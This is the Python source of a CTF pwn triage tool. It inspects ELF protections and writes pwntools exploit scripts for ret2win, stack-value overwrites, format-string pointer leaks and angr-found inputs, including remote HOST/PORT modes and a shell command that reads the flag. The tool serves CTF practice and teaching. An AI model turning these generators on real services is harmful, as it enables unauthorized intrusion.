#!/usr/bin/env python3
"""Minstrel Binerio: lightweight, local-first pwn challenge triage assistant."""
from __future__ import annotations

import argparse
import hashlib
import os
import re
import shutil
import subprocess
import sys
import tempfile
import textwrap
import time
from pathlib import Path
from typing import Iterable

VERSION = "0.8.4"
RED = "\033[1;31m"
DARK_RED = "\033[38;5;124m"
GRAY = "\033[38;5;250m"
MUTED = "\033[38;5;242m"
YELLOW = "\033[1;33m"
CYAN = "\033[1;36m"
GREEN = "\033[1;32m"
RESET = "\033[0m"

DANGEROUS_IMPORTS = {
    "gets": "unbounded input; inspect stack buffers and call sites",
    "strcpy": "unbounded copy; check source and destination lengths",
    "strcat": "unbounded concatenation; check destination capacity",
    "sprintf": "unbounded formatting; inspect format and destination size",
    "scanf": "format-dependent input; check width specifiers and pointers",
    "printf": "check for attacker-controlled format strings",
    "read": "check whether the requested length exceeds the destination",
    "memcpy": "check whether the copied length is attacker-controlled",
    "puts": "useful output path / possible win-function clue",
    "system": "command execution import; inspect only within the challenge context",
}
WIN_HINT = re.compile(r"(?:^|[^a-z])(win|flag|print_flag|give_flag|secret|success|shell|get_flag)(?:$|[^a-z])", re.I)


def color(text: str, code: str) -> str:
    if not sys.stdout.isatty() or os.environ.get("NO_COLOR"):
        return text
    return f"{code}{text}{RESET}"


def run_tool(args: list[str], timeout: int = 8) -> str:
    try:
        proc = subprocess.run(args, capture_output=True, text=True, timeout=timeout, check=False)
        return (proc.stdout + proc.stderr).strip()
    except (OSError, subprocess.TimeoutExpired) as exc:
        return f"[unavailable: {exc}]"


def tool_version(name: str) -> str:
    if name in {"pwntools", "angr"}:
        module, distribution = ("pwn", "pwntools") if name == "pwntools" else ("angr", "angr")
        check = ("import importlib.util, importlib.metadata; "
                 f"print(importlib.metadata.version('{distribution}') if importlib.util.find_spec('{module}') else 'not installed')")
        try:
            proc = subprocess.run([sys.executable, "-c", check], capture_output=True, text=True, timeout=3)
            return proc.stdout.strip() or "not installed"
        except (OSError, subprocess.TimeoutExpired):
            return "not installed"
    if not shutil.which(name):
        return "not installed"
    flags = {"gdb": ["--version"], "python3": ["--version"], "checksec": ["--version"]}
    output = run_tool([name, *flags.get(name, ["--version"])], 2).splitlines()
    return output[0][:90] if output else "installed"


def checked_binary(value: str) -> Path:
    path = Path(value).expanduser().resolve()
    if not path.is_file():
        raise ValueError(f"binary does not exist or is not a regular file: {path}")
    if not os.access(path, os.R_OK):
        raise ValueError(f"binary is not readable: {path}")
    return path


def validated_endpoint(host: str, port: int | str) -> tuple[str, int]:
    """Validate an explicitly supplied challenge endpoint before embedding it."""
    if not host or host != host.strip() or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise ValueError("HOST must be non-empty and contain no whitespace/control characters")
    try:
        numeric_port = int(port)
    except (TypeError, ValueError) as exc:
        raise ValueError("PORT must be an integer from 1 to 65535") from exc
    if not 1 <= numeric_port <= 65535:
        raise ValueError("PORT must be an integer from 1 to 65535")
    return host, numeric_port


def write_output(path: Path, content: str, executable: bool = True, force: bool = False) -> None:
    """Write generated files atomically and avoid overwriting user data by default."""
    path = Path(os.path.abspath(path.expanduser()))
    path.parent.mkdir(parents=True, exist_ok=True)
    if path.is_symlink():
        raise ValueError(f"refusing to write through symlink: {path}")
    if path.exists() and not force:
        raise FileExistsError(f"output exists: {path} (choose another path or pass --force)")
    fd, temp_name = tempfile.mkstemp(prefix=f".{path.name}.", suffix=".tmp", dir=str(path.parent))
    temp_path = Path(temp_name)
    try:
        mode = 0o700 if executable else 0o600
        os.fchmod(fd, mode)
        with os.fdopen(fd, "w", encoding="utf-8", newline="\n") as stream:
            stream.write(content)
            stream.flush()
            os.fsync(stream.fileno())
        if force:
            if path.is_symlink():
                raise ValueError(f"refusing to replace symlink: {path}")
            os.replace(temp_path, path)
        else:
            try:
                os.link(temp_path, path)
            except FileExistsError as exc:
                raise FileExistsError(f"output appeared during write: {path}") from exc
            temp_path.unlink()
    finally:
        try:
            temp_path.unlink()
        except FileNotFoundError:
            pass


def parse_elf(binary: Path) -> dict:
    hdr = run_tool(["readelf", "-h", str(binary)]) if shutil.which("readelf") else ""
    phdr = run_tool(["readelf", "-W", "-l", str(binary)]) if shutil.which("readelf") else ""
    symbols = run_tool(["readelf", "-Ws", str(binary)]) if shutil.which("readelf") else ""
    dyn = run_tool(["readelf", "-Ws", "--dyn-syms", str(binary)]) if shutil.which("readelf") else ""
    file_info = run_tool(["file", "-b", str(binary)]) if shutil.which("file") else ""
    symbol_row = re.compile(r"^\s*\d+:\s+\S+\s+\d+\s+\S+\s+\S+\s+\S+\s+\S+\s+(\S+)")
    imported = set()
    for line in dyn.splitlines():
        row_match = symbol_row.match(line)
        if row_match and re.search(r"\bUND\b", line):
            name = row_match.group(1)
            if name not in {"UND", ""}:
                imported.add(name.split("@", 1)[0])
    names = set()
    for line in symbols.splitlines():
        row_match = symbol_row.match(line)
        if row_match and not re.search(r"\bUND\b", line):
            name = row_match.group(1)
            if name not in {"ABS", "UND"}:
                names.add(name.split("@", 1)[0])
    arch = re.search(r"Machine:\s*(.+)", hdr)
    kind = re.search(r"Type:\s*([^\n]+)", hdr)
    nx = "NX: unknown"
    stack_line = next((x for x in phdr.splitlines() if "GNU_STACK" in x), "")
    if stack_line:
        fields = stack_line.split()
        flags = fields[6] if len(fields) > 6 else ""
        nx = "NX: disabled" if "E" in flags else "NX: enabled"
    canary = "stack_chk_fail" in symbols or "__stack_chk_fail" in dyn
    relro = "RELRO: partial" if "GNU_RELRO" in phdr else "RELRO: none"
    dynamic = run_tool(["readelf", "-d", str(binary)]) if shutil.which("readelf") else ""
    bind_now = bool(re.search(r"BIND_NOW|FLAGS.*\bNOW\b", dynamic))
    if bind_now:
        relro = "RELRO: full"
    pie = bool(kind and "DYN" in kind.group(1) and "INTERP" in phdr)
    return {
        "file": file_info or "ELF (file utility unavailable)",
        "arch": arch.group(1).strip() if arch else "unknown",
        "type": kind.group(1).strip() if kind else "unknown",
        "pie": pie,
        "nx": nx,
        "canary": canary,
        "relro": relro,
        "imports": sorted(imported),
        "symbols": sorted(names),
        "raw_symbols": symbols,
    }


def likely_vulnerability(imports: Iterable[str]) -> list[str]:
    out = []
    for name in sorted(set(imports)):
        if name in DANGEROUS_IMPORTS:
            out.append(f"{name}(): {DANGEROUS_IMPORTS[name]}")
    return out


def strategy_for(info: dict) -> list[str]:
    plan = []
    if not info["canary"] and info["nx"] == "NX: disabled":
        plan.append("Stack overwrite may be feasible; executable stack is reported. Confirm input bounds and control-flow reachability in a debugger.")
    elif info["nx"] == "NX: enabled":
        plan.append("NX is enabled: do not assume injected stack code will run. For an authorized toy challenge, investigate ret2win / ROP after finding a controlled return address.")
    if info["canary"]:
        plan.append("Stack canary detected: a control-flow overwrite generally needs a legitimate leak or a challenge-specific bypass.")
    if info["pie"]:
        plan.append("PIE appears enabled: code addresses vary; look for an intended address disclosure before using symbol addresses.")
    else:
        plan.append("PIE appears disabled: code addresses may be stable for this local build; validate at runtime.")
    if info["relro"] == "RELRO: full":
        plan.append("Full RELRO detected: treat GOT overwrite techniques as unavailable.")
    if any(WIN_HINT.search(sym) for sym in info["symbols"]):
        candidates = [s for s in info["symbols"] if WIN_HINT.search(s)]
        plan.append("Possible challenge success/flag symbols: " + ", ".join(candidates[:12]))
    if not plan:
        plan.append("No obvious high-level path detected. Static triage is not proof that the binary is exploitable or solvable.")
    return plan


def analyze(binary: Path) -> tuple[dict, list[str]]:
    if not shutil.which("readelf"):
        raise RuntimeError("readelf is required for ELF triage (install binutils).")
    info = parse_elf(binary)
    if not info["arch"] or info["arch"] == "unknown":
        raise RuntimeError("Could not parse ELF headers. Is this a Linux ELF binary?")
    vulns = likely_vulnerability(info["imports"])
    return info, vulns


def print_report(binary: Path, info: dict, vulns: list[str]) -> None:
    print(color("\n  MINSTREL Binerio :: Local Binary Triage", RED))
    print(color("  ━" * 36, DARK_RED))
    print(f"  Target   : {binary}")
    print(f"  Format   : {info['file']}")
    print(f"  Arch     : {info['arch']} | {info['type']}")
    print(f"  Protections: {info['nx']} | Canary: {'yes' if info['canary'] else 'no/unknown'} | PIE: {'yes' if info['pie'] else 'no/unknown'} | {info['relro']}")
    print(color("\n  Possible review points", YELLOW))
    if vulns:
        for item in vulns:
            print(f"   • {item}")
    else:
        print("   • No common risky imports found (not proof of safety).")
    print(color("\n  Suggested next steps", RED))
    for item in strategy_for(info):
        print(f"   • {item}")
    print(color("\n  Limits: static heuristics only; no universal auto-exploit. Local binary only.", MUTED))


def write_scaffold(binary: Path, output: Path, force: bool = False) -> None:
    content = f'''#!/usr/bin/env python3
"""Educational pwntools scaffold for an explicitly authorized local CTF binary.
Fill in OFFSET and PAYLOAD after verifying the challenge in GDB. No remote mode.
"""
from pwn import *

context.binary = ELF({str(binary)!r}, checksec=False)
context.log_level = "info"
OFFSET = None  # TODO: determine with a cyclic pattern + debugger
PAYLOAD = b""  # TODO: build the challenge-specific payload

if OFFSET is None or not PAYLOAD:
    raise SystemExit("Set OFFSET and PAYLOAD after analyzing your authorized local challenge.")

io = process(context.binary.path)
io.sendline(PAYLOAD)
io.interactive()
'''
    write_output(output, content, executable=True, force=force)


def find_ret2win(binary: Path) -> tuple[int, int, str]:
    """Infer a common i386/x86-64 stack overwrite and fixed success symbol from ELF code."""
    info, _ = analyze(binary)
    if "X86-64" in info["arch"]:
        frame_register, saved_return_size = "rbp", 8
    elif "80386" in info["arch"] or "i386" in info["arch"].lower():
        frame_register, saved_return_size = "ebp", 4
    else:
        raise RuntimeError(f"automatic ret2win supports i386/x86-64 only (found {info['arch']})")
    if "EXEC" not in info["type"] and not info["pie"]:
        raise RuntimeError("target is not a runnable ELF executable; shared libraries need a different analysis path")
    if info["pie"]:
        raise RuntimeError("PIE is enabled; a fixed success-function address is not reliable")
    if info["canary"]:
        raise RuntimeError("stack canary detected; this simple ret2win path cannot bypass it")
    disasm = run_tool(["objdump", "-d", "-Mintel", str(binary)])
    if disasm.startswith("[unavailable:"):
        raise RuntimeError("objdump is required for automatic offset discovery")
    lines = disasm.splitlines()
    offset = None
    call_pattern = re.compile(r"<(gets|read|fgets)(?:@plt)?(?:@[^>]*)?>")
    for index, line in enumerate(lines):
        call = call_pattern.search(line)
        if not call:
            continue
        window = lines[max(0, index - 10):index]
        local_buffer = None
        for prior in reversed(window):
            match = re.search(rf"lea\s+\w+,\s*\[{frame_register}-0x([0-9a-fA-F]+)\]", prior)
            if match:
                local_buffer = int(match.group(1), 16)
                break
        if local_buffer is None:
            continue
        kind = call.group(1)
        if kind == "gets":
            offset = local_buffer + saved_return_size
            break
        size_reg = "edx" if kind == "read" else "esi"
        size_match = next((re.search(rf"mov\s+{size_reg},\s*0x([0-9a-fA-F]+)", prior) for prior in reversed(window)
                           if re.search(rf"mov\s+{size_reg},\s*0x([0-9a-fA-F]+)", prior)), None)
        required = local_buffer + saved_return_size * 2 + (1 if kind == "fgets" else 0)
        if size_match and int(size_match.group(1), 16) >= required:
            offset = local_buffer + saved_return_size
            break
    if offset is None:
        raise RuntimeError("no supported oversized stack input found (supported: gets, read with constant oversized length, fgets with oversized length)")
    nm = run_tool(["nm", "-n", str(binary)])
    candidates = []
    for line in nm.splitlines():
        match = re.match(r"^\s*([0-9a-fA-F]+)\s+[Tt]\s+(\S+)$", line)
        if match and WIN_HINT.search(match.group(2)):
            candidates.append((match.group(2), int(match.group(1), 16)))
    if not candidates:
        raise RuntimeError("no likely win/flag function symbol found; a known success target is needed")
    candidates.sort(key=lambda pair: (pair[0].lower() not in {"win", "ret2win", "print_flag", "get_flag"}, pair[0]))
    symbol, address = candidates[0]
    return offset, address, symbol


def _frame_displacement(match: re.Match[str]) -> int:
    """Convert a frame operand like rbp-0x24 to a signed byte displacement."""
    sign, magnitude = match.groups()
    amount = int(magnitude, 16)
    return amount if sign == "+" else -amount


def find_stack_value_overwrite(binary: Path) -> tuple[int, int, int, str, str]:
    """Find a conservative gets() -> compared stack-value overwrite candidate.

    This is useful for beginner challenges where a local integer controls a
    success branch. It intentionally only reasons about a fixed frame pointer,
    an unbounded gets() call, and a nearby equality comparison with an immediate.
    """
    info, _ = analyze(binary)
    arch = info["arch"]
    if "X86-64" in arch:
        frame_register = "rbp"
        arch_name = "amd64"
    elif "80386" in arch or "i386" in arch.lower():
        frame_register = "ebp"
        arch_name = "i386"
    else:
        raise RuntimeError(f"stack-value overwrite helper supports x86 only (found {arch})")
    if info["canary"]:
        raise RuntimeError("stack canary detected; refusing stack-value overwrite generation")
    disasm = run_tool(["objdump", "-d", "-Mintel", str(binary)])
    if disasm.startswith("[unavailable:"):
        raise RuntimeError("objdump is required for stack-value overwrite discovery")
    header = re.compile(r"^([0-9a-fA-F]+) <([^>]+)>:$")
    functions: list[tuple[str, list[str]]] = []
    current_name: str | None = None
    current_lines: list[str] = []
    for line in disasm.splitlines():
        found_header = header.match(line.strip())
        if found_header:
            if current_name is not None:
                functions.append((current_name, current_lines))
            current_name = found_header.group(2)
            current_lines = []
        elif current_name is not None:
            current_lines.append(line)
    if current_name is not None:
        functions.append((current_name, current_lines))

    frame_operand = rf"\[{frame_register}([+-])0x([0-9a-fA-F]+)\]"
    frame_operand_re = re.compile(frame_operand)
    call_pattern = re.compile(r"<(gets)(?:@plt)?>")
    direct_cmp = re.compile(
        rf"cmp\s+(BYTE|WORD|DWORD|QWORD) PTR {frame_operand},\s*(0x[0-9a-fA-F]+|[0-9]+)"
    )
    register_cmp = re.compile(r"cmp\s+(e?[a-z]{2,3}|r(?:ax|bx|cx|dx)),\s*(0x[0-9a-fA-F]+|[0-9]+)")
    memory_load = re.compile(
        rf"mov\s+(e?[a-z]{{2,3}}|r(?:ax|bx|cx|dx)),\s*(BYTE|WORD|DWORD|QWORD) PTR {frame_operand}"
    )
    widths = {"BYTE": 1, "WORD": 2, "DWORD": 4, "QWORD": 8}

    for function_name, lines in functions:
        for call_index, line in enumerate(lines):
            if not call_pattern.search(line):
                continue
            buffer_disp = None
            for prior in reversed(lines[max(0, call_index - 12):call_index]):
                if "lea" not in prior:
                    continue
                candidate = frame_operand_re.search(prior)
                if candidate:
                    buffer_disp = _frame_displacement(candidate)
                    break
            if buffer_disp is None:
                continue
            for cmp_index, cmp_line in enumerate(lines[call_index + 1:min(len(lines), call_index + 36)], call_index + 1):
                text = cmp_line.split("#", 1)[0]
                direct = direct_cmp.search(text)
                if direct:
                    width_name, sign, magnitude, raw_value = direct.groups()
                    target_disp = int(magnitude, 16) * (1 if sign == "+" else -1)
                    value = int(raw_value, 0)
                    width = widths[width_name]
                else:
                    reg_cmp_match = register_cmp.search(text)
                    if not reg_cmp_match:
                        continue
                    register, raw_value = reg_cmp_match.groups()
                    value = int(raw_value, 0)
                    loaded = None
                    for prior in reversed(lines[max(call_index + 1, cmp_index - 4):cmp_index]):
                        load = memory_load.search(prior.split("#", 1)[0])
                        if load and load.group(1) == register:
                            loaded = load
                            break
                    if not loaded:
                        continue
                    _, width_name, sign, magnitude = loaded.groups()
                    target_disp = int(magnitude, 16) * (1 if sign == "+" else -1)
                    width = widths[width_name]
                offset = target_disp - buffer_disp
                if not 0 < offset <= 2048 or value < 0 or value >= 1 << (width * 8):
                    continue
                packed = value.to_bytes(width, "little")
                if b"\n" in packed:
                    continue
                return offset, value, width, function_name, arch_name
    raise RuntimeError("no supported gets() buffer-to-stack equality check found")


def has_system_shell(binary: Path) -> bool:
    """Recognize the common CTF system("/bin/sh") success path without running it."""
    info, _ = analyze(binary)
    if "system" not in info["imports"]:
        return False
    needle = b"/bin/sh"
    overlap = b""
    try:
        with binary.open("rb") as stream:
            while chunk := stream.read(1024 * 1024):
                data = overlap + chunk
                if needle in data:
                    return True
                overlap = data[-(len(needle) - 1):]
    except OSError:
        return False
    return False


def stack_value_exploit_script(binary: Path, offset: int, value: int, width: int,
                               arch: str, host: str, port: int,
                               auto_shell_command: bool = False, cwd: Path | None = None) -> str:
    packer = {1: "p8", 2: "p16", 4: "p32", 8: "p64"}[width]
    return f'''#!/usr/bin/env python3
"""Candidate data-only stack overwrite for an authorized local CTF/lab."""
import os
import sys
import time
from pwn import *

context.arch = {arch!r}
context.os = "linux"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd or binary.parent)!r}
HOST = {host!r}
PORT = {port}
OFFSET = {offset}
VALUE = {value}
WIDTH = {width}
AUTO_SHELL_COMMAND = {(b"/bin/cat flag; exit" if auto_shell_command else b"")!r}

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

if len(sys.argv) not in (1, 3):
    raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
if len(sys.argv) == 3:
    io = connect_remote(sys.argv[1], sys.argv[2])
elif HOST and PORT:
    io = connect_remote(HOST, PORT)
else:
    os.chdir(LOCAL_CWD)
    io = process(BINARY)

payload = b"A" * OFFSET + {packer}(VALUE)
io.send(payload + b"\\n")
if AUTO_SHELL_COMMAND:
    # Only enabled when static inspection found system("/bin/sh") in this ELF.
    # Let gets() finish so stdio cannot prefetch the follow-up shell command.
    time.sleep(0.1)
    io.sendline(AUTO_SHELL_COMMAND)
    try:
        result = io.recvall(timeout=3)
        print(result.decode("latin-1", errors="replace"))
    except Exception as exc:
        print(f"Automatic flag read failed: {{exc}}; switching to interactive mode")
        io.interactive()
else:
    io.interactive()
'''


def detect_format_string_sink(source: Path) -> str | None:
    """Return a likely attacker-controlled printf format argument from C source."""
    try:
        text = source.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    text = re.sub(r"/\*.*?\*/|//[^\n]*", " ", text, flags=re.S)
    patterns = (
        r"\bprintf\s*\(\s*([A-Za-z_]\w*)\s*(?:,|\))",
        r"\bfprintf\s*\(\s*(?:stdout|stderr)\s*,\s*([A-Za-z_]\w*)\s*(?:,|\))",
    )
    for pattern in patterns:
        match = re.search(pattern, text)
        if match:
            return match.group(1)
    return None


def multistage_heap_fsb_plan(source: Path, binary: Path) -> dict | None:
    """Derive stack argument positions for the supplied staged heap-pointer FSB shape."""
    try:
        text = source.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return None
    code = re.sub(r"/\*.*?\*/|//[^\n]*", " ", text, flags=re.S)
    required = ("brochamporado", "haha_crazy", "secret.txt", "printf(input)", 'scanf("%p"')
    if not all(item in code for item in required):
        return None
    info, _ = analyze(binary)
    if "X86-64" not in info["arch"] or info["canary"]:
        raise RuntimeError("staged heap-pointer format solver requires x86-64 without stack canary")
    disasm = run_tool(["objdump", "-d", "-Mintel", str(binary)])
    main_match = re.search(r"(?ms)^([0-9a-fA-F]+) <main>:\n(.*?)(?=^[0-9a-fA-F]+ <|\Z)", disasm)
    if not main_match:
        raise RuntimeError("could not isolate main() disassembly for staged format solver")
    lines = main_match.group(2).splitlines()
    frame = next((re.search(r"sub\s+rsp,0x([0-9a-fA-F]+)", line) for line in lines[:8]
                  if re.search(r"sub\s+rsp,0x([0-9a-fA-F]+)", line)), None)
    if not frame:
        raise RuntimeError("main() does not use the expected frame-pointer stack layout")
    frame_size = int(frame.group(1), 16)
    heap_slot = None
    for index, line in enumerate(lines):
        if "<malloc@plt>" not in line:
            continue
        for following in lines[index + 1:index + 6]:
            match = re.search(r"mov\s+QWORD PTR \[rbp-0x([0-9a-fA-F]+)\],rax", following)
            if match:
                heap_slot = int(match.group(1), 16)
                break
        if heap_slot is not None:
            break
    if heap_slot is None:
        raise RuntimeError("could not find the malloc result's local stack slot")
    array_store = re.compile(r"mov\s+QWORD PTR \[rbp\+rax\*8-0x([0-9a-fA-F]+)\],rdx")
    array_match = next((array_store.search(line) for line in lines if array_store.search(line)), None)
    if not array_match:
        raise RuntimeError("could not infer the local pointer-array base from main()")
    array_base = int(array_match.group(1), 16)
    array_indices = re.findall(r"haha_crazy\s*\[\s*(\d+)\s*\]", code)
    if not array_indices:
        raise RuntimeError("could not parse the requested haha_crazy array element")
    array_index = int(array_indices[-1])
    q3_slot = array_base - array_index * 8
    input_slot = None
    for index, line in enumerate(lines):
        if "<fgets@plt>" not in line:
            continue
        for previous in reversed(lines[max(0, index - 5):index]):
            match = re.search(r"lea\s+rax,\[rbp-0x([0-9a-fA-F]+)\]", previous)
            if match:
                input_slot = int(match.group(1), 16)
                break
        if input_slot is not None:
            break
    if input_slot is None:
        raise RuntimeError("could not infer the format-string input buffer's stack slot")
    if input_slot <= heap_slot or input_slot <= q3_slot or (input_slot - heap_slot) % 8 or (input_slot - q3_slot) % 8:
        raise RuntimeError("derived stack slots do not align with x86-64 positional argument slots")
    heap_arg = 10 + (input_slot - heap_slot) // 8
    q3_arg = 10 + (input_slot - q3_slot) // 8
    secret_length_match = re.search(r"strncmp\s*\(\s*input\s*,\s*brochamporado\s*,\s*(\d+)\s*\)", code)
    if not secret_length_match:
        raise RuntimeError("could not infer the secret comparison length")
    secret_length = int(secret_length_match.group(1))
    secret_path = source.parent / "secret.txt"
    if secret_path.is_symlink() or not secret_path.is_file():
        raise RuntimeError("auto-solving this staged format challenge requires adjacent secret.txt")
    secret = secret_path.read_bytes()[:secret_length]
    if len(secret) != secret_length:
        raise RuntimeError("secret.txt is shorter than the comparison length")
    if not (1 <= heap_arg <= 99999 and 1 <= q3_arg <= 99999):
        raise RuntimeError("derived printf argument positions are outside the supported range")
    return {"heap_arg": heap_arg, "q3_arg": q3_arg, "secret_hex": secret.hex(),
            "secret_length": secret_length, "frame_size": frame_size}


def multistage_heap_fsb_script(binary: Path, plan: dict, host: str, port: int, cwd: Path) -> str:
    return f'''#!/usr/bin/env python3
"""Interactive staged format-string resolver for an authorized CTF/lab target."""
import os
import re
import sys
from pwn import *

context.arch = "amd64"
context.log_level = "error"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd)!r}
HOST = {host!r}
PORT = {port}
HEAP_ARG = {plan["heap_arg"]}
Q3_ARG = {plan["q3_arg"]}
SECRET = bytes.fromhex({plan["secret_hex"]!r})

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

if len(sys.argv) not in (1, 3):
    raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
if len(sys.argv) == 3:
    io = connect_remote(sys.argv[1], sys.argv[2])
elif HOST and PORT:
    io = connect_remote(HOST, PORT)
else:
    os.chdir(LOCAL_CWD)
    io = process(BINARY)

def leak_pointer(argument):
    io.sendline(f"%{{argument}}$p".encode())
    line = io.recvline().strip()
    if not re.fullmatch(rb"0x[0-9a-fA-F]+", line):
        raise RuntimeError(f"unexpected positional leak at argument {{argument}}: {{line!r}}")
    io.recvuntil(b"> ")
    return line

io.recvuntil(b"> ")
heap_pointer = leak_pointer(HEAP_ARG)
stack_pointer = leak_pointer(Q3_ARG)
io.sendline(b"enough")
io.recvuntil(b"QUESTION NO 1: ")
io.sendline(heap_pointer)
io.recvuntil(b"QUESTION NO 2: ")
io.sendline(SECRET)
io.recvuntil(b"QUESTION NO 3: ")
io.sendline(stack_pointer)
result = io.recvall(timeout=3)
print(result.decode("latin-1", errors="replace"), end="")
'''


def format_probe_script(binary: Path, host: str, port: int, cwd: Path | None = None) -> str:
    """Create a read-only %p leak probe; it never uses the %n write conversion."""
    return f'''#!/usr/bin/env python3
"""Authorized CTF format-string triage. Probes positional %p reads only.
May open up to two fresh sessions of 32 positional probes each; flag recognition is heuristic.
"""
import os
import re
import sys
from pwn import *

context.arch = "amd64"
context.log_level = "error"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd or binary.parent)!r}
HOST = {host!r}
PORT = {port}
MAX_INDEX = 64
BATCH_SIZE = 32
FLAG_RE = re.compile(rb"(?:picoCTF|academy|HTB|flag|ctf|pwn(?:\\.college)?)\\{{[^}}\\r\\n]{{1,200}}\\}}", re.I)

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

def start():
    if len(sys.argv) not in (1, 3):
        raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
    if len(sys.argv) == 3:
        return connect_remote(sys.argv[1], sys.argv[2])
    if HOST and PORT:
        return connect_remote(HOST, PORT)
    return process(BINARY, cwd=LOCAL_CWD)

leaks = []
for first in range(1, MAX_INDEX + 1, BATCH_SIZE):
    last = min(first + BATCH_SIZE, MAX_INDEX + 1)
    payload = b"|".join(f"@@{{i}}:%{{i}}$p@@".encode() for i in range(first, last))
    try:
        io = start()
        io.sendline(payload)
        try:
            output = io.recvall(timeout=1.5)
        except EOFError:
            output = b""
        except Exception as exc:
            print(f"Session {{first}}-{{last - 1}} failed: {{exc}}")
            output = b""
        finally:
            io.close()
    except Exception as exc:
        print(f"Could not open session {{first}}-{{last - 1}}: {{exc}}")
        continue
    leaks.append(output)
    packed = bytearray()
    for match in re.finditer(rb"@@\\d+:(0x[0-9a-fA-F]+|\\(nil\\))@@", output):
        token = match.group(1)
        if token == b"(nil)":
            continue
        try:
            packed.extend(int(token, 16).to_bytes(8, "little", signed=False).rstrip(b"\\0"))
        except (OverflowError, ValueError):
            pass
    candidate = output + b"\\n" + bytes(packed)
    found = FLAG_RE.search(candidate)
    if found:
        print("Possible flag:", found.group(0).decode("latin-1", errors="replace"))
        raise SystemExit(0)

print("No flag-shaped string found automatically. Leak output follows for manual review:")
for index, output in enumerate(leaks, 1):
    print(f"\\n--- batch {{index}} ---")
    print(output.decode("latin-1", errors="replace"))
'''


def write_format_probe(binary: Path, output: Path, remote: tuple[str, int] | None = None,
                       force: bool = False, cwd: Path | None = None) -> None:
    host, port = remote if remote else ("", 0)
    write_output(output, format_probe_script(binary, host, port, cwd), executable=True, force=force)


def symbolic_payload(binary: Path, timeout_seconds: int = 8) -> tuple[bytes, str]:
    """Bounded optional angr search for input reaching a success-named function."""
    deadline = time.monotonic() + timeout_seconds
    try:
        import angr
        import claripy
    except ImportError as exc:
        raise RuntimeError("symbolic mode needs optional angr: activate a venv and install angr") from exc
    info, _ = analyze(binary)
    if "X86-64" not in info["arch"]:
        raise RuntimeError("symbolic helper currently supports x86-64 ELF targets only")
    if info["pie"] or info["canary"]:
        raise RuntimeError("symbolic-to-script mode currently refuses PIE/canary builds to avoid unstable remote payloads")
    symbols = [name for name in info["symbols"] if WIN_HINT.search(name)]
    if not symbols:
        raise RuntimeError("no success-named function found for symbolic reachability")
    project = angr.Project(str(binary), auto_load_libs=False)
    targets = set()
    target_names = {}
    for name in symbols:
        symbol = project.loader.find_symbol(name)
        if symbol is not None:
            targets.add(symbol.rebased_addr)
            target_names[symbol.rebased_addr] = name
    if not targets:
        raise RuntimeError("success symbols could not be resolved by angr")
    if time.monotonic() >= deadline:
        raise RuntimeError("angr initialization exceeded the symbolic search budget")
    for input_size in (32, 64, 128, 256):
        if time.monotonic() >= deadline:
            break
        user_input = claripy.BVS(f"binerio_stdin_{input_size}", input_size * 8)
        stream_data = claripy.Concat(user_input, claripy.BVV(0x0a, 8))
        state = project.factory.full_init_state(
            args=[str(binary)],
            stdin=angr.SimFileStream(name="stdin", content=stream_data, has_end=True),
        )
        state.options.add(angr.options.ZERO_FILL_UNCONSTRAINED_MEMORY)
        state.options.add(angr.options.ZERO_FILL_UNCONSTRAINED_REGISTERS)
        simgr = project.factory.simulation_manager(state)
        for _ in range(300):
            if not simgr.active or time.monotonic() >= deadline:
                break
            simgr.step()
            found_state = next((item for item in simgr.active if item.addr in targets), None)
            if found_state is not None:
                result = found_state.solver.eval(user_input, cast_to=bytes) + b"\n"
                return result, target_names[found_state.addr]
            if len(simgr.active) > 64:
                simgr.active = simgr.active[:64]
    raise RuntimeError(f"angr did not reach a success function within {timeout_seconds}s/300 steps per input size")


def symbolic_exploit_script(binary: Path, payload: bytes, symbol: str,
                            host: str, port: int, cwd: Path | None = None) -> str:
    return f'''#!/usr/bin/env python3
"""Bounded symbolic-input result for an authorized CTF/lab target."""
import os
import sys
from pwn import *

context.arch = "amd64"
context.os = "linux"
BINARY = {str(binary)!r}
LOCAL_CWD = {str(cwd or binary.parent)!r}
HOST = {host!r}
PORT = {port}
TARGET = {symbol!r}
PAYLOAD = bytes.fromhex({payload.hex()!r})

def connect_remote(host, port):
    if not host or any(char.isspace() or ord(char) < 33 or ord(char) == 127 for char in host):
        raise SystemExit("HOST must be non-empty and contain no whitespace/control characters")
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise SystemExit("PORT must be an integer from 1 to 65535")
    if not 1 <= port <= 65535:
        raise SystemExit("PORT must be an integer from 1 to 65535")
    return remote(host, port)

if len(sys.argv) not in (1, 3):
    raise SystemExit(f"Usage: {{sys.argv[0]}} [HOST PORT]")
if len(sys.argv) == 3:
    io = connect_remote(sys.argv[1], sys.argv[2])
elif HOST and PORT:
    io = connect_remote(HOST, PORT)
else:
    os.chdir(LOCAL_CWD)
    io = process(BINARY)
print(f"Sending bounded symbolic input targeting {{TARGET}}")
io.send(PAYLOAD)
io.interactive()
'''


